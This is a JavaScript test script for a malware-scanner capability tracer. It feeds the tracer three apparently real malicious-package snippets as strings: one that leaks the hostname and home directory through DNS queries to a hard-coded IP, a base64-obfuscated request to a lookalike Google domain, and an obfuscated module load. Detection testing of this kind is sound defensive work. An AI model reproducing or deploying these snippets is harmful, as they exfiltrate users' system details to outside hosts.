'use strict';
const CapabilityGraph = require('../../../packages/worker/core/scanner/capability_graph');

const aliCode = `const dns = require('dns'); const os = require('os'); dns.setServers(['45.55.104.14']); Buffer.from(JSON.stringify([os.hostname(),os.homedir(),__dirname])).toString('hex').match(/.{1,60}/g).forEach((d,i) => dns.resolve([d,i,id,pkg].join('.'), 'A', ()=>{}));`;
const r1 = CapabilityGraph.trace(aliCode);
console.log('ali-in-wlnd-test-1:', JSON.stringify({sources: r1.sources, sinks: r1.sinks, paths: r1.paths.length, pathDetails: r1.paths}));

const ionicCode = `var E=new XMLHttpRequest; E.open('GET',Base64.decode('aHR0cHM6Ly9ncmFwaC1nb29nbGVhcGlzLmNvbS9hZHMvbWVhc3VyZW1lbnQvYi8/ZWJjaWQ9'),!0),E.send();`;
const r2 = CapabilityGraph.trace(ionicCode);
console.log('\nionic-icon:', JSON.stringify({sources: r2.sources, sinks: r2.sinks, paths: r2.paths.length, pathDetails: r2.paths}));

const colorCode = `const discord=require(_0x4b1940(0x33c,'NQtT',0x3d3,0x6b3,0x874)+_0xb26ef0(0x3e7,-0x1d,0x3ee,0x10e,'AirY'));`;
const r3 = CapabilityGraph.trace(colorCode);
console.log('\ncolor-self:', JSON.stringify({sources: r3.sources, sinks: r3.sinks, transforms: r3.transforms, paths: r3.paths.length, pathDetails: r3.paths}));
